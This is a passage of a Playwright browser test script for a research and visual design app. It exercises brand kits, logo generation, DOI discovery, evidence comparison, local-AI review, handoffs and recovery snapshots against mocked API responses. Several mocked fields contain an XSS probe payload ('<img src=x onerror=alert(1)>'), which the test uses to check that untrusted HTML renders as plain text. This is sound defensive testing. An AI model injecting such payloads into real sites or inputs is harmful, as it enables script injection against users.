  await page.waitForFunction(()=>decodeURIComponent(document.querySelector('#vsOutput a[download]')?.href||'').includes('.pptx'));
  assert.equal(await page.locator('#vsOutput a[download]').count()>=2,true,
    'multi-page editable PowerPoint must provide an editable project download');
  await page.locator('#vsFormat').selectOption('pdf');
  const exportingPdf=page.waitForResponse(r=>r.url().includes('/api/visual/studio/document/export')&&
    r.request().method()==='POST');
  await page.locator('#vsExport').click();
  const pdfResponse=await exportingPdf;
  assert.equal(pdfResponse.status(),200,await pdfResponse.text());
  assert.equal((await pdfResponse.json()).page_count,2);
  await page.waitForFunction(()=>decodeURIComponent(document.querySelector('#vsOutput a[download]')?.href||'').includes('.pdf'));
  await page.screenshot({path:path.join(output,'visual-studio-v8-multipage-export.png')});
  await page.locator('#vsFormat').selectOption('png');
  assert.match(await page.locator('#vsPageExportHint').innerText(),/Only page/);
  // v9: Save a brand kit, reload it and prove that one explicit approval
  // can validate and restyle both native pages without flattening them.
  await openVisualSection('vsAdvBrand');
  await page.locator('#vsBrandCapture').click();
  await page.locator('#vsBrandName').fill('QA visual identity');
  const kitSaving=page.waitForResponse(r=>r.url().includes('/api/visual/studio/brand-kits/save')&&
    r.request().method()==='POST');
  await page.locator('#vsBrandSave').click();
  const kitSaveResponse=await kitSaving;
  assert.equal(kitSaveResponse.status(),200,await kitSaveResponse.text());
  const kitPath=(await kitSaveResponse.json()).path;
  await page.waitForFunction(path=>document.querySelector('#vsBrandKits')?.value===path,kitPath);
  await page.locator('#vsBrandName').fill('Temporary edit');
  const kitLoading=page.waitForResponse(r=>r.url().includes('/api/visual/studio/brand-kits/load')&&
    r.request().method()==='GET');
  await page.locator('#vsBrandLoad').click();
  assert.equal((await kitLoading).status(),200);
  await page.waitForFunction(() => document.querySelector('#vsBrandName')?.value === 'QA visual identity');
  assert.equal(await page.locator('#vsBrandName').inputValue(),'QA visual identity');
  await page.locator('#vsBrandHeading').fill('30');
  acceptMwDialog();
  const kitChecking=page.waitForResponse(r=>r.url().includes('/api/visual/studio/document/validate')&&
    r.request().method()==='POST');
  await page.locator('#vsBrandApplyAll').click();
  const kitCheckResponse=await kitChecking;
  assert.equal(kitCheckResponse.status(),200,await kitCheckResponse.text());
  await page.locator('#vsPageTabs [data-page-index="1"]').click();
  await page.locator('#vsElement').selectOption('0');
  assert.equal(await page.locator('#vsProperties [data-key="font_size"]').inputValue(),'30');
  await page.locator('#vsPageTabs [data-page-index="0"]').click();
  await page.locator('#vsElement').selectOption('0');
  assert.equal(await page.locator('#vsProperties [data-key="font_size"]').inputValue(),'30');
  await page.locator('#vsUndo').click();
  await page.locator('#vsElement').selectOption('0');
  assert.equal(await page.locator('#vsProperties [data-key="font_size"]').inputValue(),'34',
    'brand application must be undoable without changing the original copy');
  await page.screenshot({path:path.join(output,'visual-studio-v9-brand-kits.png')});
  // Confirm the saved kit is only a reusable style reference; deleting it
  // must never remove any existing draft or its underlying artwork.
  acceptMwDialog();
  const deletingKit=page.waitForResponse(r=>r.url().includes('/api/visual/studio/brand-kits/delete')&&
    r.request().method()==='POST');
  await page.locator('#vsBrandDelete').click();
  assert.equal((await deletingKit).status(),200);

  // Layout 10: exercise the actual prompt rail and deterministic generator.
  // A generated canvas must never discard a multi-page project without consent.
  await page.locator('#vsPrompt').fill('a minimal paw mark for a pet bakery');
  await page.locator('[data-vs-kind="logo"]').click();
  const cancelGeneration = dismissMwDialog();
  await page.locator('#vsMakeIt').click();
  await cancelGeneration;
  await page.waitForFunction(() => !document.querySelector('#vsMakeIt')?.disabled);
  assert.equal(await page.locator('#vsPageTabs [data-page-index]').count(),2);
  assert.match(await page.locator('#vsStatus').innerText(), /Generation cancelled/);
  const confirmGeneration = acceptMwDialog();
  const generation = page.waitForResponse(r => r.url().includes('/api/visual/studio/generate') &&
    r.request().method() === 'POST');
  await page.locator('#vsMakeIt').click();
  await confirmGeneration;
  const generatedResponse = await generation;
  assert.equal(generatedResponse.status(), 200);
  const generated = await generatedResponse.json();
  assert.equal(generated.editable, true);
  assert.ok(generated.groups.includes('mark'));
  await page.locator('#vsLayers [data-layer-key="group:mark"][data-layer-act="select"]').waitFor();
  await page.waitForFunction(() => !document.querySelector('#vsMakeIt')?.disabled &&
    document.querySelector('#vsStage')?.getAttribute('aria-busy') === 'false');
  await page.screenshot({path:path.join(output,'visual-studio-layout10-generated-logo.png')});
  const variation = page.waitForResponse(r => r.url().includes('/api/visual/studio/generate') &&
    r.request().method() === 'POST');
  await page.locator('#vsVariation').click();
  const variationResponse = await variation;
  assert.equal(variationResponse.status(), 200);
  assert.notDeepEqual((await variationResponse.json()).spec, generated.spec);
  await page.waitForFunction(() => !document.querySelector('#vsVariation')?.disabled &&
    document.querySelector('#vsStage')?.getAttribute('aria-busy') === 'false');

  // Dedicated Research Studio V1: sources are existing private saved docs;
  // evidence must be hash-pinned and saved as a new immutable project.
  await page.locator('.nav [data-page="research"]').click();
  await page.locator('#rsTitle').waitFor();
  await page.locator('#rsTitle').fill('Browser verified research');
  await page.locator('#rsQuestion').fill('What original body wording is in the document smoke report?');
  await page.waitForFunction(source=>[...document.querySelectorAll('#rsSourceList input')]
    .some(x=>x.value===source),savedDraft);
  await page.locator('#rsSourceList input[value="'+savedDraft+'"]').check();
  await page.waitForFunction(()=>document.querySelector('#rsSelected')?.textContent==='1 of 5 selected');
  const findingResearch=page.waitForResponse(r=>
    r.url().includes('/api/research/studio/query')&&r.request().method()==='POST');
  await page.locator('#rsFind').click();
  const researchResponse=await findingResearch;
  assert.equal(researchResponse.status(),200,await researchResponse.text());
  const researchReport=(await researchResponse.json()).result;
  assert.equal(researchReport.read_only,true);
  assert.equal(researchReport.source_count,1);
  assert.ok(researchReport.evidence.length>=1,'V1 must show genuine local quote evidence');
  assert.equal(researchReport.evidence[0].source,savedDraft);
  assert.equal(researchReport.evidence[0].page,null);
  assert.equal(researchReport.applied,false);
  await page.waitForFunction(()=>document.querySelectorAll('#rsEvidence .rs-excerpt').length>0);
  assert.equal(await page.locator('#rsCopy').isDisabled(),false);
  const saveResearch=page.waitForResponse(r=>
    r.url().includes('/api/research/studio/save')&&r.request().method()==='POST');
  await page.locator('#rsSave').click();
  const savedResearch=await saveResearch;
  assert.equal(savedResearch.status(),200,await savedResearch.text());
  const researchPath=(await savedResearch.json()).path;
  assert.ok(researchPath.endsWith('.research.json'));
  await page.waitForFunction(p=>document.querySelector('#rsProjects')?.value===p,researchPath);
  acceptMwDialog();
  await page.locator('#rsOpen').click();
  await page.waitForFunction(()=>document.querySelector('#rsStatus')?.textContent?.includes('Historical project loaded'));
  assert.equal(await page.locator('#rsSourceStates .rs-current').count(),1);
  const historical=await page.request.get(base+'/api/research/studio/open?path='+encodeURIComponent(researchPath));
  assert.equal(historical.status(),200);
  assert.equal((await historical.json()).source_status[0].status,'current');
  await page.screenshot({path:path.join(output,'research-studio-v1-evidence-workspace.png')});

  // V2 public discovery: browser UI uses deterministic mock registry responses.
  // Actual safe network, robots, checksum, DOI and offline behaviours run in Python tests.
  let v2SavedMeta=false;
  const v2Paper={
    doi:'10.5555/research-security.2026',
    title:'<img src=x onerror=alert(1)> Evidence and resilience in secure release automation',
    authors:['Amina Test','Sam Researcher'],
    venue:'Journal of Test Engineering', publication_date:'2026-11',
    type:'journal-article',registry:'Crossref',
    registry_url:'https://api.crossref.org/works/10.5555/research-security.2026',
    doi_url:'https://doi.org/10.5555/research-security.2026',
    retrieved_at:'2026-11-08T12:00:00+00:00',metadata_only:true
  };
  const v2Mock=body=>({status:200,contentType:'application/json',body:JSON.stringify(body)});
  await page.route('**/api/research/studio/discovery/search',route=>
    route.fulfill(v2Mock({provider:'crossref',query:'secure release',results:[v2Paper],
      retrieved_at:'2026-11-08T12:00:00+00:00',not_verified_claims:true})));
  await page.route('**/api/research/studio/discovery/verify-doi',route=>
    route.fulfill(v2Mock({metadata:v2Paper,verified_in:'Crossref',
      registry_record_found:true,research_claims_verified:false,full_text_downloaded:false})));
  await page.route('**/api/research/studio/discovery/save-doi',route=>{
    v2SavedMeta=true;
    return route.fulfill(v2Mock({path:'artifacts/research/sources/source-aaaaaaaaaaaaaaaaaaaaaaaa.source.json',
      already_saved:false,metadata:v2Paper,citation_ready:false,source_files_modified:false}));
  });
  await page.route('**/api/research/studio/discovery/saved',route=>
    route.fulfill(v2Mock({sources:v2SavedMeta?[v2Paper]:[],metadata_only:true})));
  await page.route('**/api/research/studio/discovery/capture-page',route=>
    route.fulfill(v2Mock({document:'artifacts/documents/web-source-bbbbbbbbbbbbbbbbbbbbbbbb.txt',
      source_url:'https://example.org/public-study',sha256:'a'.repeat(64),
      provenance:'artifacts/research/pages/web-bbbbbbbbbbbbbbbbbbbbbbbb.web.json',
      user_confirmed:true,claim_verification:false})));
  assert.equal(await page.locator('#rdTitle').isVisible(),true);
  await page.locator('#rdQuery').fill('secure release');
  await page.locator('#rdSearchForm button').click();
  await page.waitForFunction(()=>document.querySelector('#rdResults .rd-record')?.textContent?.includes('Evidence and resilience'));
  assert.equal(await page.locator('#rdResults img').count(),0,'untrusted publisher HTML must remain plain text');
  assert.match(await page.locator('#rdResults').innerText(),/10\.5555\/research-security\.2026/);
  assert.equal(await page.locator('#rdResults .rd-record').count(),1);
  await page.locator('#rdResults').getByRole('button',{name:'Save verified metadata'}).click();
  assert.match(await page.locator('#rdStatus').innerText(),/acknowledgement/);
  await page.locator('#rdConfirmSave').check();
  acceptMwDialog();
  await page.locator('#rdResults').getByRole('button',{name:'Save verified metadata'}).click();
  await page.waitForFunction(()=>document.querySelector('#rdSaved .rd-record')?.textContent?.includes('Journal of Test Engineering'));
  assert.equal(v2SavedMeta,true);
  await page.locator('#rdDoi').fill('10.5555/research-security.2026');
  await page.locator('#rdDoiForm button').click();
  await page.waitForFunction(()=>document.querySelector('#rdCount')?.textContent?.includes('Verified Crossref DOI'));
  assert.match(await page.locator('#rdStatus').innerText(),/does not establish peer review/);
  await page.locator('#rdPageUrl').fill('https://example.org/public-study');
  await page.locator('#rdCaptureForm button').click();
  assert.match(await page.locator('#rdStatus').innerText(),/Explicitly authorise/);
  await page.locator('#rdConfirmCapture').check();
  acceptMwDialog();
  await page.locator('#rdCaptureForm button').click();
  await page.waitForFunction(()=>document.querySelector('#rdStatus')?.textContent?.includes('Webpage text captured'));
  await page.screenshot({path:path.join(output,'research-studio-v2-scholar-source-discovery.png')});
  await page.unrouteAll();

  // V3 end-to-end real source-pinned comparison (not mocked): a newly saved V1
  // project referencing two existing documents, genuine extracted source quotes,
  // human support/contradict labels, save and historical reopen.
  // The browser's actual authenticated fetch context carries its launch session.
  // Playwright's independent page.request client does not carry that session.
  const v3Request=({route,body})=>page.evaluate(async args=>{
    const init=args.body===undefined?{}:{
      method:'POST',headers:{'Content-Type':'application/json'},
      body:JSON.stringify(args.body),
    };
    const response=await fetch(args.route,init);
    return {status:response.status,body:await response.text()};
  },{route,body});
  const [v3InfoOne,v3InfoTwo]=await Promise.all([
    v3Request({route:'/api/documents/research/source-info?path='+encodeURIComponent(savedDraft)}),
    v3Request({route:'/api/documents/research/source-info?path='+encodeURIComponent(savedV2)}),
  ]);
  assert.equal(v3InfoOne.status,200,v3InfoOne.body);
  assert.equal(v3InfoTwo.status,200,v3InfoTwo.body);
  const v3ProjectPayload={
    title:'V3 browser-evidence comparison',
    question:'What original body wording is present in the document smoke report?',
    notes:'Two original documents, human-assessed context only.',
    mode:'evidence',
    sources:[JSON.parse(v3InfoOne.body),JSON.parse(v3InfoTwo.body)].map(x=>({
      path:x.path,sha256:x.sha256,
    })),
  };
  const v3ProjectResult=await v3Request({route:'/api/research/studio/save',
    body:v3ProjectPayload});
  assert.equal(v3ProjectResult.status,200,v3ProjectResult.body);
  const v3ProjectPath=JSON.parse(v3ProjectResult.body).path;
  await page.locator('#rcTitle').waitFor();
  await page.locator('#rcRefreshProjects').click();
  await page.waitForFunction(p=>[...document.querySelectorAll('#rcProject option')]
    .some(x=>x.value===p),v3ProjectPath);
  await page.locator('#rcProject').selectOption(v3ProjectPath);
  const v3Preparing=page.waitForResponse(r=>
    r.url().includes('/api/research/studio/compare/prepare')&&r.request().method()==='POST');
  await page.locator('#rcPrepare').click();
  const v3Prepared=await v3Preparing;
  assert.equal(v3Prepared.status(),200,await v3Prepared.text());
  const v3PreparedData=await v3Prepared.json();
  assert.equal(v3PreparedData.no_model,true);
  assert.equal(v3PreparedData.source_count,2);
  assert.ok(v3PreparedData.evidence_count>=2);
  await page.waitForFunction(()=>document.querySelectorAll('#rcSourceCards .rc-source').length===2);
  const v3Sources=page.locator('#rcSourceCards .rc-source');
  const sourceA=v3Sources.first(),sourceB=v3Sources.last();
  assert.ok(await sourceA.locator('.rc-passage').count()>0);
  assert.ok(await sourceB.locator('.rc-passage').count()>0);
  await sourceA.locator('select[data-rc-stance]').first().selectOption('supports');
  await sourceA.locator('textarea[data-rc-rationale]').first().fill(
    'This original excerpt appears in the first source document.');
  await sourceB.locator('select[data-rc-stance]').first().selectOption('contradicts');
  await sourceB.locator('textarea[data-rc-rationale]').first().fill(
    'This reviewer considers the second source to challenge the claim.');
  await sourceA.locator('select[data-rc-method]').selectOption('observational');
  await sourceB.locator('select[data-rc-quality]').selectOption('moderate');
  await sourceB.locator('textarea[data-rc-limits]').fill(
    'Only a constrained development test case; not a scientific validity finding.');
  const v3PreviewPromise=page.waitForResponse(r=>
    r.url().includes('/api/research/studio/compare/preview')&&r.request().method()==='POST');
  await page.locator('#rcPreview').click();
  const v3PreviewResponse=await v3PreviewPromise;
  assert.equal(v3PreviewResponse.status(),200,await v3PreviewResponse.text());
  const v3Report=(await v3PreviewResponse.json()).report;
  assert.equal(v3Report.disagreement_flag,true);
  assert.equal(v3Report.science_verified,false);
  assert.equal(v3Report.counts.supports,1);
  assert.equal(v3Report.counts.contradicts,1);
  assert.equal(v3Report.source_count,2);
  await page.waitForFunction(()=>document.querySelector('#rcSummary')?.textContent?.
    includes('Reviewer-labelled disagreement'));
  await page.locator('#rcSave').click();
  assert.match(await page.locator('#rcStatus').innerText(),/Acknowledge/);
  await page.locator('#rcConfirm').check();
  acceptMwDialog();
  const v3Saving=page.waitForResponse(r=>
    r.url().includes('/api/research/studio/compare/save')&&r.request().method()==='POST');
  await page.locator('#rcSave').click();
  const v3SavedResponse=await v3Saving;
  assert.equal(v3SavedResponse.status(),200,await v3SavedResponse.text());
  const v3SavedPath=(await v3SavedResponse.json()).path;
  assert.ok(v3SavedPath.endsWith('.comparison.json'));
  const v3Historical=await v3Request({route:
    '/api/research/studio/compare/open?path='+encodeURIComponent(v3SavedPath)});
  assert.equal(v3Historical.status,200,v3Historical.body);
  assert.equal(JSON.parse(v3Historical.body).project_status,'current');
  await page.waitForFunction(p=>document.querySelector('#rcReviews')?.value===p,v3SavedPath);
  await page.locator('#rcOpen').click();
  await page.waitForFunction(()=>document.querySelector('#rcStatus')?.textContent?.includes('Historical review loaded'));
  assert.equal(await page.locator('#rcEditor').isVisible(),false);
  assert.equal(await page.locator('#rcMatrix .rc-matrix-source').count(),2);
  await page.screenshot({path:path.join(output,'research-studio-v3-comparison-review.png')});

  // V4 browser contract: V3 review selection is REAL; DOI data and publication
  // responses are deterministic, mocked external-provider-independent fixtures.
  // Python tests separately exercise actual Word build and source verification.
  const v4Metadata=[
    {path:'artifacts/research/sources/source-aaaaaaaaaaaaaaaaaaaaaaaa.source.json',
      sha256:'1'.repeat(64),doi:'10.5555/browser-source-a.2026',
      title:'<img src=x onerror=alert(1)> Source A test record',
      authors:['A. Example'],publication_date:'2026',
      retrieved_at:'2026-11-08T12:00:00+00:00',venue:'Fixture Journal'},
    {path:'artifacts/research/sources/source-bbbbbbbbbbbbbbbbbbbbbbbb.source.json',
      sha256:'2'.repeat(64),doi:'10.5555/browser-source-b.2025',
      title:'Second source test record',authors:['B. Example'],
      publication_date:'2025',retrieved_at:'2026-11-08T12:00:00+00:00',
      venue:'Fixture Journal'}
  ];
  const v4Sources=v3PreparedData.project.sources;
  const v4PrepareData={
    comparison_path:v3SavedPath,comparison_sha256:'c'.repeat(64),
    sources:v4Sources,source_status:v3PreparedData.source_status,
    claim:'Local reviewer comparison of original document text.',
    review_complete:true,metadata_records:v4Metadata,
    no_network_requests:true,source_files_modified:false,
  };
  const v4Mock=body=>({status:200,contentType:'application/json',body:JSON.stringify(body)});
  let v4PreflightRequests=0,v4DraftRequests=0;
  await page.route('**/api/research/studio/publish/prepare',route=>
    route.fulfill(v4Mock(v4PrepareData)));
  await page.route('**/api/research/studio/publish/preflight',async route=>{
    const input=route.request().postDataJSON();
    v4PreflightRequests++;
    assert.equal(input.bindings.length,2);
    assert.ok(input.bindings.every(x=>x.confirm_same_publication===true));
    assert.equal(input.style,'ieee');
    return route.fulfill(v4Mock({
      ready:true,word_build_valid:true,word_bytes:3607,
      reference_count:2,citation_style:'ieee',
      formatted_references:[
        '[1] A. Example, "Source A test record," 2026. doi: 10.5555/browser-source-a.2026.',
        '[2] B. Example, "Second source test record," 2025. doi: 10.5555/browser-source-b.2025.'
      ],
      report_markdown:'# Human-reviewed evidence report\n\nVerified reviewer evidence with [@r1] and [@r2].',
      warnings:['The author must check original publication metadata.'],
      source_bindings:input.bindings,no_files_saved:true,
      no_network_requests:true,science_verified:false,
      manual_reference_check_required:true,
    }));
  });
  await page.route('**/api/research/studio/publish/save-draft',route=>{
    v4DraftRequests++;
    const data=route.request().postDataJSON();
    assert.equal(data.acknowledgement,'SAVE DRAFT');
    assert.equal(data.confirm_checked_references,true);
    return route.fulfill(v4Mock({
      path:'artifacts/documents/fixture-report.document.json',
      editable_in:'Document Assistant',create_only:true,
      reference_count:2,citation_style:'ieee',source_files_modified:false,
    }));
  });
  await page.waitForFunction(()=>document.querySelector('#rpComparison')!==null);
  await page.locator('#rpRefresh').click();
  await page.waitForFunction(p=>[...document.querySelectorAll('#rpComparison option')]
    .some(x=>x.value===p),v3SavedPath);
  await page.locator('#rpComparison').selectOption(v3SavedPath);
  await page.locator('#rpPrepare').click();
  await page.waitForFunction(()=>document.querySelectorAll('#rpBindings .rp-link-card').length===2);
  assert.equal(await page.locator('#rpBindings img').count(),0,
    'DOI registry titles must render as safe text');
  const v4BindingCards=page.locator('#rpBindings .rp-link-card');
  await v4BindingCards.nth(0).locator('select[data-rp-record]').selectOption(v4Metadata[0].path);
  await v4BindingCards.nth(1).locator('select[data-rp-record]').selectOption(v4Metadata[1].path);
  await page.locator('#rpReportTitle').fill('Browser-tested academic evidence report');
  await page.locator('#rpAuthor').fill('Author Example');
  await page.locator('#rpIntroduction').fill('This bounded test checks evidence citations and report structure.');
  await page.locator('#rpLimitations').fill('These citations are mock records for UI testing, not real scholarly publications.');
  await page.locator('#rpConclusion').fill('The final interpretation requires the reviewer to check the original context.');
  await page.locator('#rpStyle').selectOption('ieee');
  await page.locator('#rpPreflight').click();
  assert.match(await page.locator('#rpStatus').innerText(),/genuine matching DOI/);
  await v4BindingCards.nth(0).locator('input[data-rp-match]').check();
  await v4BindingCards.nth(1).locator('input[data-rp-match]').check();
  const v4Preflighting=page.waitForResponse(r=>
    r.url().includes('/api/research/studio/publish/preflight')&&r.request().method()==='POST');
  await page.locator('#rpPreflight').click();
  const v4Preflight=await v4Preflighting;
  assert.equal(v4Preflight.status(),200,await v4Preflight.text());
  assert.equal(v4PreflightRequests,1);
  await page.waitForFunction(()=>document.querySelector('#rpReviewStatus')?.textContent?.
    includes('Document build passed'));
  assert.equal(await page.locator('#rpReferences li').count(),2);
  assert.equal(await page.locator('#rpSaveDraft').isDisabled(),false);
  await page.locator('#rpSaveDraft').click();
  assert.match(await page.locator('#rpStatus').innerText(),/Confirm source-to-DOI/);
  await page.locator('#rpConfirm').check();
  acceptMwDialog();
  await page.locator('#rpSaveDraft').click();
  await page.waitForFunction(()=>document.querySelector('#rpOutput')?.textContent?.
    includes('fixture-report.document.json'));
  assert.equal(v4DraftRequests,1);
  assert.equal(await page.locator('#rpOutput a').count(),1);
  await page.screenshot({path:path.join(output,'research-studio-v4-academic-report.png')});

  // V5 browser: real V3 comparison selection; deterministic local-model response
  // fixture. Python contract tests separately exercise the server's strict
  // source revalidation and actual loopback-only HTTP transport.
  const v5Evidence=[{
    id:'S1-01',source:v4Sources[0].path,sha256:v4Sources[0].sha256,
    page:null,section:'Original saved text',offset:0,
    quote:'<img src=x onerror=alert(1)> Signed release checks were associated with lower deployment risk.',
    reviewer_stance:'supports'
  }];
  const v5Points=[{
    id:'P1',claim:'Signed release checks were associated with lower deployment risk in the reported case study.',
    evidence_ids:['S1-01'],uncertainty:'Limited, reviewer-described evidence is not a verified causal finding.',
    review_required:true,scientifically_verified:false
  }];
  const v5Draft='artifacts/research/ai/proposals/proposal-'+'a'.repeat(24)+'.ai.json';
  const v5Digest='f'.repeat(64);
  let v5Generated=false,v5Reviewed=0;
  await page.route('**/api/research/studio/ai/prepare',route=>{
    const input=route.request().postDataJSON();
    assert.equal(input.comparison_path,v3SavedPath);
    assert.equal(input.comparison_sha256,v4PrepareData.comparison_sha256);
    return route.fulfill(v4Mock({
      comparison_path:v3SavedPath,comparison_sha256:v4PrepareData.comparison_sha256,
      claim:v4PrepareData.claim,evidence:v5Evidence,source_count:2,
      human_review_complete:true,model_invoked:false,no_network_requests:true
    }));
  });
  await page.route('**/api/research/studio/ai/generate',route=>{
    const input=route.request().postDataJSON();
    assert.equal(input.acknowledgement,'ANALYSE LOCALLY');
    assert.equal(input.confirm_local_model,true);
    v5Generated=true;
    return route.fulfill(v4Mock({
      path:v5Draft,sha256:v5Digest,points:v5Points,evidence:v5Evidence,
      model:'fixture-local-ollama',provider:'ollama-loopback',
      human_review_required:true,scientifically_verified:false,no_cloud_fallback:true,
      published:false
    }));
  });
  await page.route('**/api/research/studio/ai/list',route=>
    route.fulfill(v4Mock({drafts:v5Generated?[{
      path:v5Draft,sha256:v5Digest,claim:v4PrepareData.claim,
      point_count:1,review_state:'unreviewed'
    }]:[],review_required:true})));
  await page.route('**/api/research/studio/ai/open?*',route=>
    route.fulfill(v4Mock({
      path:v5Draft,sha256:v5Digest,points:v5Points,evidence:v5Evidence,
      comparison_status:'current',historical_snapshot:true,
      human_review_required:true,science_verified:false
    })));
  await page.route('**/api/research/studio/ai/save-review',route=>{
    const input=route.request().postDataJSON();
    assert.equal(input.acknowledgement,'SAVE HUMAN REVIEW');
    assert.equal(input.confirm_unverified,true);
    assert.equal(input.draft_path,v5Draft);
    assert.equal(input.decisions.length,1);
    assert.equal(input.decisions[0].decision,'retain_for_review');
    v5Reviewed++;
    return route.fulfill(v4Mock({
      path:'artifacts/research/ai/reviews/review-'+'b'.repeat(24)+'.ai-review.json',
      reviewed:1,retained_for_review:1,published:false,source_files_modified:false
    }));
  });
  await page.locator('#raiTitle').waitFor();
  await page.locator('#raiRefresh').click();
  await page.waitForFunction(p=>[...document.querySelectorAll('#raiComparison option')]
    .some(x=>x.value===p),v3SavedPath);
  await page.locator('#raiComparison').selectOption(v3SavedPath);
  await page.locator('#raiPrepare').click();
  await page.waitForFunction(()=>document.querySelector('#raiGenerate')?.disabled===false);
  await page.locator('#raiGenerate').click();
  assert.match(await page.locator('#raiStatus').innerText(),/Explicitly consent/);
  await page.locator('#raiConsent').check();
  acceptMwDialog();
  await page.locator('#raiGenerate').click();
  await page.waitForFunction(()=>document.querySelectorAll('#raiPoints .rai-point').length===1);
  assert.equal(v5Generated,true);
  assert.equal(await page.locator('#raiPoints img').count(),0,
    'AI and cited source HTML are untrusted plain text');
  assert.match(await page.locator('#raiPoints').innerText(),/Limited, reviewer-described evidence/);
  await page.locator('#raiSaveReview').click();
  assert.match(await page.locator('#raiStatus').innerText(),/Confirm your individual review/);
  await page.locator('#raiHumanConfirm').check();
  await page.locator('[data-rai-decision="P1"]').selectOption('retain_for_review');
  await page.locator('[data-rai-note="P1"]').fill(
    'This claim is retained only for further manual examination of the original study.');
  acceptMwDialog();
  await page.locator('#raiSaveReview').click();
  await page.waitForFunction(()=>document.querySelector('#raiStatus')?.textContent?.
    includes('Saved 1 human review'));
  assert.equal(v5Reviewed,1);
  await page.locator('#raiReloadDrafts').click();
  await page.locator('#raiDrafts').selectOption(v5Draft);
  await page.locator('#raiOpen').click();
  await page.waitForFunction(()=>document.querySelector('#raiReviewState')?.textContent?.
    includes('Historical proposal'));
  await page.screenshot({path:path.join(output,'research-studio-v5-local-ai-review.png')});

  // V6 — original evidence and human review must cross studios only on approval.
  const v6ReviewPath='artifacts/research/ai/reviews/review-'+'b'.repeat(24)+'.ai-review.json';
  const v6ReviewSha='c'.repeat(64);
  const v6Audit='artifacts/research/handoffs/handoff-'+'d'.repeat(24)+'.handoff.json';
  const v6DevFile='artifacts/research/handoffs/developer-'+'e'.repeat(24)+'.md';
  let v6Saved=0;
  await page.route('**/api/research/studio/handoff/sources',route=>
    route.fulfill(v4Mock({
      comparisons:[{path:v3SavedPath,sha256:v4PrepareData.comparison_sha256,
        claim:v4PrepareData.claim}],
      human_reviews:[{path:v6ReviewPath,sha256:v6ReviewSha,
        comparison_path:v3SavedPath,count:1}]
    })));
  await page.route('**/api/research/studio/handoff/preview',route=>{
    const input=route.request().postDataJSON();
    assert.equal(input.target,'developer');
    assert.equal(input.comparison_path,v3SavedPath);
    assert.equal(input.review_path,v6ReviewPath);
    return route.fulfill(v4Mock({
      target:'developer',preview:'Untrusted source data: <img src=x onerror=alert(1)>\nSHA-256 checked.',
      evidence_count:2,retained_unverified_count:1,
      sources:[],publication_ready:false
    }));
  });
  await page.route('**/api/research/studio/handoff/save',route=>{
    const input=route.request().postDataJSON();
    assert.equal(input.acknowledgement,'CREATE REVIEW-ONLY HANDOFF');
    assert.equal(input.confirm_sources_checked,true);
    assert.equal(input.confirm_no_publication,true);
    assert.equal(input.review_sha256,v6ReviewSha);
    v6Saved++;
    return route.fulfill(v4Mock({
      path:v6Audit,sha256:'a'.repeat(64),target:'developer',
      target_path:v6DevFile,target_sha256:'f'.repeat(64),
      evidence_count:2,human_review_required:true,publication_ready:false,
      source_files_modified:false,model_invoked:false,external_action_performed:false
    }));
  });
  await page.route('**/api/research/studio/handoff/list',route=>
    route.fulfill(v4Mock({handoffs:v6Saved?[{
      path:v6Audit,sha256:'a'.repeat(64),target:'developer',
      target_path:v6DevFile,research_question:v4PrepareData.claim,
      created_at:'2026-11-09T06:00:00Z'
    }]:[]})));
  await page.route('**/api/research/studio/handoff/open?*',route=>
    route.fulfill(v4Mock({
      path:v6Audit,target:'developer',target_path:v6DevFile,
      source_status:'current',target_status:'current',
      evidence:[{id:'S1-01'}],retained_unverified_observations:[{id:'P1'}],
      publication_ready:false,audit_is_cryptographically_signed:false
    })));
  await page.locator('#rshTitle').waitFor();
  await page.locator('#rshRefresh').click();
  await page.waitForFunction(p=>[...document.querySelectorAll('#rshComparison option')]
    .some(x=>x.value===p),v3SavedPath);
  await page.locator('#rshComparison').selectOption(v3SavedPath);
  await page.locator('#rshReview').selectOption(v6ReviewPath);
  await page.locator('#rshTarget').selectOption('developer');
  assert.equal(await page.locator('#rshSave').isDisabled(),true);
  await page.locator('#rshPreview').click();
  await page.waitForFunction(()=>document.querySelector('#rshPreviewSummary')?.
    textContent?.includes('2 source excerpts'));
  assert.match(await page.locator('#rshEvidence').innerText(),/Untrusted source data/);
  assert.equal(await page.locator('#rshEvidence img').count(),0,
    'Untrusted source HTML must never render as DOM markup');
  await page.locator('#rshConsent').check();
  acceptMwDialog();
  await page.locator('#rshSave').click();
  await page.waitForFunction(()=>document.querySelector('#rshStatus')?.
    textContent?.includes('Audited hand-off created'));
  assert.equal(v6Saved,1);
  await page.locator('#rshHistory').selectOption(v6Audit);
  await page.locator('#rshOpen').click();
  await page.waitForFunction(()=>document.querySelector('#rshDetails')?.
    textContent?.includes('Original source evidence: current'));
  await page.screenshot({path:path.join(output,'research-studio-v6-cross-studio-handoff.png')});

  // V7 — inspect read-only integrity, explicit backup consent and isolated staging.
  const v7Recovery='artifacts/research/recovery/snapshots/backup-'+'f'.repeat(24)+'.recovery.json';
  const v7Archive='artifacts/research/recovery/snapshots/backup-'+'f'.repeat(24)+'.research.zip';
  const v7Digest='e'.repeat(64);
  let v7Saved=0,v7Staged=0;
  await page.route('**/api/research/studio/acceptance/audit',route=>{
    const chosen=route.request().postDataJSON();
    assert.equal(chosen.comparison_path,v3SavedPath);
    assert.equal(chosen.comparison_sha256,v4PrepareData.comparison_sha256);
    assert.equal(chosen.review_path,v6ReviewPath);
    assert.equal(chosen.handoff_path,v6Audit);
    return route.fulfill(v4Mock({
      comparison_path:v3SavedPath,comparison_sha256:chosen.comparison_sha256,
      checked_artifacts:[{role:'original_source',path:'uploads/<img src=x onerror=alert(1)>.txt',
        sha256:'f'.repeat(64),bytes:500}],
      checked_source_count:2,checked_bytes:500,elapsed_ms:5.1,
      integrity:'verified_against_selected_sha256',
      manual_acceptance:[{item:'Verify all citations manually',
        status:'not_certified_by_software'}],
      science_verified:false,publication_ready:false,store_release_approved:false,
      no_model_invocation:true,no_network_request:true,originals_modified:false
    }));
  });
  await page.route('**/api/research/studio/acceptance/snapshot',route=>{
    const input=route.request().postDataJSON();
    assert.equal(input.acknowledgement,'SAVE PRIVATE RESEARCH RECOVERY');
    assert.equal(input.confirm_no_publication,true);
    assert.equal(input.handoff_path,v6Audit);
    v7Saved++;
    return route.fulfill(v4Mock({
      path:v7Recovery,sha256:v7Digest,
      archive_path:v7Archive,archive_sha256:'b'.repeat(64),
      file_count:4,checked_bytes:500,
      create_only:true,source_files_modified:false,published:false
    }));
  });
  await page.route('**/api/research/studio/acceptance/list',route=>
    route.fulfill(v4Mock({snapshots:v7Saved?[{
      path:v7Recovery,sha256:v7Digest,
      created_at:'2026-11-09T07:10:00Z',file_count:4
